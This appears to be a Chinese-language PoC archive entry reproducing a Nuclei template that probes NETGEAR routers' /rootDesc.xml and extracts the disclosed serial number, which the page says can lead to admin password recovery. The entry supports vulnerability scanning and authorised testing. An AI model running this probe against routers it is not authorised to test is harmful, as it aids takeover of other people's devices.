---
title: 'netgear-router-exposure: NETGEAR Routers - Serial Number Disclosure'
cve: ''
severity: 中危
type: ''
vendor: netgear
product: NETGEAR Routers
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netgear-router-exposure.yaml
biupoc_url: https://poc.biu.life/ti/Ow43EXQI343LJ84_IcjSbxS4SRqJZ3gf3xKA7b4iUDhPLQ7vQIwFBB_z7sn9bBnIeMLYGv3HkgB0V9M-UjDPC1F1vSvup_Nh9mj7m1A3IgKfGFX3ww
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-30570.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netgear-router-exposure.yaml
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/vulnerabilities/other/netgear-router-exposure.yaml
- https://kb.netgear.com/27253/NETGEAR-Product-Vulnerability-Advisory-Authentication-Bypass-and-Information-Disclosure-on-Home-Routers
- https://www.exploit-db.com/exploits/41205
- https://nvd.nist.gov/vuln/detail/CVE-2023-34283
---

# netgear-router-exposure: NETGEAR Routers - Serial Number Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ow43EXQI343LJ84_IcjSbxS4SRqJZ3gf3xKA7b4iUDhPLQ7vQIwFBB_z7sn9bBnIeMLYGv3HkgB0V9M-UjDPC1F1vSvup_Nh9mj7m1A3IgKfGFX3ww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：NETGEAR Routers
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Multiple NETGEAR router models disclose their serial number which can be used to obtain the admin password if password recovery is enabled.

## PoC

```yaml
id: netgear-router-exposure

info:
  name: NETGEAR Routers - Serial Number Disclosure
  author: geeknik
  severity: medium
  description: |
    Multiple NETGEAR router models disclose their serial number which can be used to obtain the admin password if password recovery is enabled.
  reference:
    - https://www.exploit-db.com/exploits/47117
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: edb,netgear,exposure,iot,router,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/rootDesc.xml"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
          - 501
        condition: or

      - type: word
        words:
          - "<serialNumber>"
          - "<deviceType>"
          - "<modelNumber>"
        condition: and

      - type: word
        part: header
        words:
          - text/xml

    extractors:
      - type: regex
        group: 1
        regex:
          - "<serialNumber>([A-Z0-9]+)<\\/serialNumber>"
# digest: 4a0a0047304502201de4dfaed249dc3d32d9d806da2491b186a48fb7a5cc65082945f1349aa5fc36022100810c67e4717f80f5c95dc0fe331d487cbb9735d4241203b52096a597cb85882c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netgear-router-exposure-netgear-routers-serial-number-disclosure.yaml`](../../pocs/2025/2025_netgear-router-exposure-netgear-routers-serial-number-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-30570.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netgear-router-exposure.yaml
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/vulnerabilities/other/netgear-router-exposure.yaml
- https://kb.netgear.com/27253/NETGEAR-Product-Vulnerability-Advisory-Authentication-Bypass-and-Information-Disclosure-on-Home-Routers
- https://www.exploit-db.com/exploits/41205
- https://nvd.nist.gov/vuln/detail/CVE-2023-34283
